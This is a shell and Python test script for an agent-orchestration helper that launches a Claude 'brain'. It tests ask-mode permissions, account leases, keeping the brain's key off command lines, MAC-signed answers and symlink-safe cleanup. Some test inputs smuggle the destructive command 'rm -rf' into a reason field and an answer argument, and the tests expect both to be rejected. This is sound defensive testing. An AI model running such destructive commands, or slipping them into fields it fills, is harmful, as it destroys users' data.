assert_contains "the brain's environment names its key file" "$WSLOG0" "\"HERDR_PEERS_BRAIN_KEY_FILE=$(state_dir)/brain-key-"
KEYS_IN_ARGV=$(printf '%s' "$WSLOG0$(cat "$FAKE_HERDR_DIR/local/runs.log")" | grep -Eo '[^0-9a-f][0-9a-f]{32}[^0-9a-f]' || true)
assert_eq "no key on any command line" "" "$KEYS_IN_ARGV"
if ls "$(state_dir)"/brain-key-* >/dev/null 2>&1; then t_fail "the key file is removed when the brain is closed"; else t_ok "the key file is removed when the brain is closed"; fi
assert_contains "pick runs in ask mode" "$(cat "$FAKE_AK_DIR/env.log")" "AGENTKIT_PERMISSIONS=ask"
assert_contains "with the kinds, the model and the owner" "$(cat "$FAKE_AK_DIR/argv.log")" "pick --kinds claude --model-for claude=sonnet --owner local:w1:p1 --max-age 300 --json"
assert_contains "the account is leased first" "$(cat "$FAKE_AK_DIR/argv.log")" "lease claude @work1 --owner local:w1:p1 --ttl 4h --purpose brain"
WSLOG=$(cat "$FAKE_HERDR_DIR/local/workspaces.log")
case "$WSLOG" in *"\"--cwd\", \"$(state_dir)/brain-"*) t_ok "the brain's home is a fresh directory of its own";; *) t_fail "the brain's home is a fresh directory of its own" "$WSLOG";; esac
assert_not_contains "never the state directory itself" "$WSLOG" "\"--cwd\", \"$(state_dir)\"]"
if ls -d "$(state_dir)"/brain-*/ >/dev/null 2>&1; then t_fail "its home is removed when the brain is closed"; else t_ok "its home is removed when the brain is closed"; fi
assert_contains "its shell finds this very helper first on PATH" "$WSLOG" "PATH=$ROOT/skills/herdr-peers/scripts:"
assert_contains "a workspace of its own is created" "$(cat "$FAKE_HERDR_DIR/local/workspaces.log")" '"--label", "autopilot brain"'
RUNLINE=$(cat "$FAKE_HERDR_DIR/local/runs.log")
assert_contains "the brain starts in that workspace's fresh pane" "$RUNLINE" '"pane": "w9:p1"'
assert_contains "with ask mode and folder trust added" "$RUNLINE" "claude @work1 --ask --trust-cwd --model sonnet"
assert_contains "and the resolved ak path first" "$RUNLINE" "$(python3 -c 'import os,sys; print(os.path.realpath(sys.argv[1]))' "$BIN/ak")"
assert_contains "the map shows the brain" "$(cat "$XDG_STATE_HOME/herdr-peers/fleet.json")" '"profile": "@work1"'
run "$HELPER" fleet ui --snapshot --width 160
assert_contains "and the watcher's header shows it" "$OUT" "brain ◎ claude @work1 starting"
assert_contains "on stop the lease is released" "$(cat "$FAKE_AK_DIR/argv.log")" "lease release claude @work1 --owner local:w1:p1"
assert_contains "and its own workspace closed" "$(cat "$FAKE_HERDR_DIR/local/workspaces.log")" '"verb": "close", "args": ["w9"]'
# a launch that fails after the lease leaks nothing: lease released, home removed
: >"$FAKE_AK_DIR/argv.log"
run env FAKE_HERDR_FAIL="workspace create" "$HELPER" autopilot --loop --once --brain
assert_rc "a failed workspace create does not fail the pass" 0
assert_contains "the lease is released" "$(cat "$FAKE_AK_DIR/argv.log")" "lease release claude @work1"
if ls -d "$(state_dir)"/brain-*/ >/dev/null 2>&1; then t_fail "and the brain home removed"; else t_ok "and the brain home removed"; fi
# the record and the out line carry why= for a retirement and an excluded profile, never free text
python3 - "$ROOT/skills/herdr-peers/scripts" <<'PY'
import json, os, sys
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import herdr_peers, autopilot, fleet_report
io = herdr_peers.AutopilotIO(herdr_peers.Store(), 'w1:p1', None, None, quiet=True)
io.record('local:w9:p1', 'claude', autopilot.Decision('leave', 'brain_replaced', 'permission_mode'), 'left', False)
io.record('local:w9:p1', 'claude', autopilot.Decision('leave', 'brain_profile_excluded', '@work1'), 'left', False)
io.record('local:w9:p1', 'claude', autopilot.Decision('leave', 'brain_replaced', 'free text; rm -rf'), 'left', False)
io.record('local:w9:p1', 'claude', autopilot.Decision('leave', 'brain_launch_failed', 'no account'), 'left', False)
notes = [r.get('note') for r in io.store.records() if r.get('role') == 'autopilot'][-4:]
assert notes[0].endswith('why=permission_mode hint=upgrade_coding_agents_kit') and notes[1].endswith('why=@work1'), notes
assert 'why=' not in notes[2] and 'why=' not in notes[3], notes
base = {'schema': fleet_report.FLEET_SCHEMA, 'machines': [], 'daemon': {'brain': {
    'state': 'none', 'kind': None, 'profile': None, 'pane': None, 'asked_last_hour': 0, 'open_questions': 0,
    'last': None, 'excluded': ['@work1'], 'retired': {'why': 'permission_mode', 'profile': '@work1', 'at': 'x'}}}}
assert fleet_report.valid_fleet(base)
for bad in ({'excluded': '@work1'}, {'excluded': [1]}, {'retired': 'gone'}, {'retired': {'why': 1, 'profile': None, 'at': 'x'}}):
    doc = json.loads(json.dumps(base)); doc['daemon']['brain'].update(bad)
    assert not fleet_report.valid_fleet(doc), bad
old = json.loads(json.dumps(base)); del old['daemon']['brain']['excluded']; del old['daemon']['brain']['retired']
assert fleet_report.valid_fleet(old), 'a 2.0.0 map without them is still read'
# an address with a trailing newline is not an address (ADDR_RE ends in \\Z, not $)
for mod in (herdr_peers, fleet_report):
    assert mod.ADDR_RE.match('local:w1:p2') and not mod.ADDR_RE.match('local:w1:p2\n'), mod.__name__
assert not fleet_report.valid_queue({'schema': 'dwp-queue-v1', 'items': [
    {'plan': 'P1', 'after': None, 'state': 'started', 'lead': 'local:w1:p2\n', 'start': 'prompt-lead'}]})
PY
assert_eq "a retirement's reason and an excluded profile are recorded; the map carries them" "0" "$?"
# an answers line longer than a read never stalls the reader
python3 - "$ROOT/skills/herdr-peers/scripts" <<'PY'
import os, sys
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import herdr_peers
io = herdr_peers.AutopilotIO(herdr_peers.Store(), 'w1:p1', None, None, quiet=True)
path = os.path.join(io.store.dir, herdr_peers.BRAIN_ANSWERS)
open(path, 'w').write('x' * (70 * 1024))
lines, off = io.brain_answers(0)
assert lines == [] and off == 70 * 1024, (len(lines), off)
open(path, 'a').write('{"qid": "q-0123456789ab", "action": "leave"}\n')
lines, off = io.brain_answers(off)
assert len(lines) == 1, lines
PY
assert_eq "an answers line longer than a read is skipped and later answers are read" "0" "$?"
# an autonomous pick, a lease held by another owner: nothing typed
for case in auto lease; do
  new_world "brain_$case"
  export FAKE_AK_DIR="$WORLD/ak"; mkdir -p "$FAKE_AK_DIR"
  printf '{"schema": "pick-v2", "interface": 1, "qualifies": true, "kind": "claude", "cli": "claude", "profile": "@work1", "launch": {"argv": ["ak", "claude", "@work1"], "env_names": [], "permissions": "%s"}}\n' \
    "$([ "$case" = auto ] && echo auto || echo ask)" >"$FAKE_AK_DIR/pick-v2.json"
  [ "$case" = lease ] && echo 1 >"$FAKE_AK_DIR/lease-rc"
  run "$HELPER" autopilot --loop --once --brain
  assert_rc "a refused launch ($case) does not fail the pass" 0
  if [ -s "$FAKE_HERDR_DIR/local/runs.log" ]; then t_fail "a refused launch ($case) types nothing"; else t_ok "a refused launch ($case) types nothing"; fi
  assert_contains "and is recorded" "$("$HELPER" log --json 2>/dev/null)" "brain_launch_failed"
done
# what a killed daemon left is swept at the next start (under the lock), and nothing else
new_world brain_sweep
SD=$(state_dir); mkdir -p "$SD/brain-Ab3_x9Zq" "$SD/brain-notahome-dir" "$WORLD/outside"
printf k >"$SD/brain-key-00112233aabbccdd"; printf x >"$WORLD/outside/keep"
ln -s "$WORLD/outside" "$SD/brain-Lnk_0000"; printf '{}\n' >"$SD/brain-answers.ndjson"
ln -s "$WORLD/outside/keep" "$SD/brain-key-ffffffffffffffff"
run sh -c "'$HELPER' autopilot start --dry-run --interval 15"
assert_rc "a continuous dry run starts" 0
for _ in $(seq 1 20); do [ -s "$SD/autopilot.json" ] && break; sleep 0.25; done; sleep 1
"$HELPER" autopilot stop >/dev/null 2>&1
if [ -e "$SD/brain-key-00112233aabbccdd" ] && [ -d "$SD/brain-Ab3_x9Zq" ]; then t_ok "a dry run never sweeps (it may run beside a live daemon's brain)"; else t_fail "a dry run never sweeps (it may run beside a live daemon's brain)"; fi
run "$HELPER" autopilot --once
assert_rc "a pass after a killed daemon runs" 0
if [ -e "$SD/brain-key-00112233aabbccdd" ] || [ -e "$SD/brain-Ab3_x9Zq" ]; then t_fail "a stale key file and brain home are swept"; else t_ok "a stale key file and brain home are swept"; fi
if [ -L "$SD/brain-Lnk_0000" ] && [ -L "$SD/brain-key-ffffffffffffffff" ] && [ -e "$WORLD/outside/keep" ] && [ -d "$SD/brain-notahome-dir" ] && [ -e "$SD/brain-answers.ndjson" ]; then
  t_ok "a symlink, its target, other names and the answers file are kept"
else t_fail "a symlink, its target, other names and the answers file are kept"; fi
# the answer verb
new_world brain_answer
run "$HELPER" autopilot answer q-0123456789ab nudge_once_more
assert_rc "autopilot answer outside the brain's environment is refused" 6
if [ -e "$(state_dir)/brain-answers.ndjson" ]; then t_fail "and records nothing"; else t_ok "and records nothing"; fi
KEYF="$(state_dir)/brain-key-0123456789abcdef"; mkdir -p "$(state_dir)"
printf 0123456789abcdef0123456789abcdef >"$KEYF"; chmod 600 "$KEYF"
export HERDR_PEERS_BRAIN_KEY_FILE="$WORLD/elsewhere/brain-key-0123456789abcdef"
mkdir -p "$WORLD/elsewhere"; cp "$KEYF" "$HERDR_PEERS_BRAIN_KEY_FILE"
run "$HELPER" autopilot answer q-0123456789ab nudge_once_more
assert_rc "a key file outside the state directory is refused" 6
export HERDR_PEERS_BRAIN_KEY_FILE="$KEYF"
run "$HELPER" autopilot answer q-0123456789ab nudge_once_more
assert_rc "autopilot answer records an answer" 0
assert_contains "with its pane and terminal" "$(cat "$(state_dir)/brain-answers.ndjson")" '"pane": "w1:p1"'
assert_contains "and the launch key's proof" "$(cat "$(state_dir)/brain-answers.ndjson")" '"mac": "'
assert_not_contains "never the key itself" "$(cat "$(state_dir)/brain-answers.ndjson")" "0123456789abcdef0123456789abcdef"
assert_eq "the answers file is private" "600" "$(python3 -c 'import os,sys; print(oct(os.stat(sys.argv[1]).st_mode & 0o777)[2:])' "$(state_dir)/brain-answers.ndjson")"
run "$HELPER" autopilot answer not-an-id leave
assert_rc "a malformed question id is a usage error" 2
run "$HELPER" autopilot answer q-0123456789ab "rm -rf"
assert_rc "an action that is not one word is a usage error" 2
run "$HELPER" autopilot run q-0123456789ab
assert_rc "answer arguments outside answer are a usage error" 2
unset HERDR_PEERS_BRAIN_KEY_FILE
export PATH=$OLDPATH
unset FAKE_AK_DIR
